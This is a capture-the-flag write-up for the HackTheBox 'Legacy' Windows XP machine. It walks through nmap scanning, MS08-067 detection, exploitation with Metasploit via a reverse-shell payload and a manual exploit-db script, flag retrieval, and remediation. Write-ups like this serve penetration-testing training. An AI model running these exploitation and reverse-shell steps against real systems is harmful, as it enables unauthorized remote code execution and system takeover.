# 🟩 HackTheBox — Legacy

**Difficulty:** Easy  
**OS:** Windows XP  
**Category:** Network Exploitation  
**Techniques:** MS08-067, SMB exploit, Metasploit, manual shellcode

---

## 📋 Summary

Legacy is a classic Windows XP machine vulnerable to MS08-067 (NetAPI) — a critical unauthenticated remote code execution vulnerability in the Windows Server service. It delivers a SYSTEM shell directly.

---

## 🔍 Step 1 — Reconnaissance

```bash
nmap -sV -sC -p- <TARGET_IP>
```

**Results:**
```
139/tcp - netbios-ssn  Microsoft Windows netbios-ssn
445/tcp - microsoft-ds Windows XP microsoft-ds
```

Only SMB exposed. Windows XP detected.

---

## 🔍 Step 2 — Vulnerability Check

```bash
nmap --script smb-vuln-ms08-067 -p 445 <TARGET_IP>
```

**Output:**
```
| smb-vuln-ms08-067: 
|   VULNERABLE:
|   Microsoft Windows system vulnerable to remote code execution (MS08-067)
|     State: LIKELY VULNERABLE
|     IDs:  CVE:CVE-2008-4250
```

Also check for MS17-010:

```bash
nmap --script smb-vuln-ms17-010 -p 445 <TARGET_IP>
```

Both vulnerabilities confirmed.

---

## 💥 Step 3 — Exploitation via MS08-067

```bash
msfconsole

use exploit/windows/smb/ms08_067_netapi
set RHOSTS <TARGET_IP>
set LHOST <YOUR_IP>
set PAYLOAD windows/shell/reverse_tcp
run
```

Shell received:

```
C:\WINDOWS\system32> whoami
NT AUTHORITY\SYSTEM
```

---

## 🔑 Step 4 — Flags

```
C:\> type "C:\Documents and Settings\john\Desktop\user.txt"
C:\> type "C:\Documents and Settings\Administrator\Desktop\root.txt"
```

---

## 🚩 Flags

| Flag | Location |
|------|----------|
| User | `C:\Documents and Settings\john\Desktop\user.txt` |
| Root | `C:\Documents and Settings\Administrator\Desktop\root.txt` |

---

## Manual Exploitation (Without Metasploit)

Use the `ms08-067.py` exploit from exploit-db:

```bash
searchsploit ms08-067
# Copy relevant exploit
python ms08-067.py <TARGET_IP> 6 445
# OS code 6 = Windows XP SP3 English
```

Set up a listener on port 443 first.

---

## 🛡️ Remediation

- Apply Microsoft patch MS08-067 (KB958644)
- Retire Windows XP — it reached end-of-life in April 2014
- Block SMB ports (139, 445) at the perimeter firewall
- Implement network segmentation for legacy systems
- Deploy IDS/IPS signatures for MS08-067 exploit patterns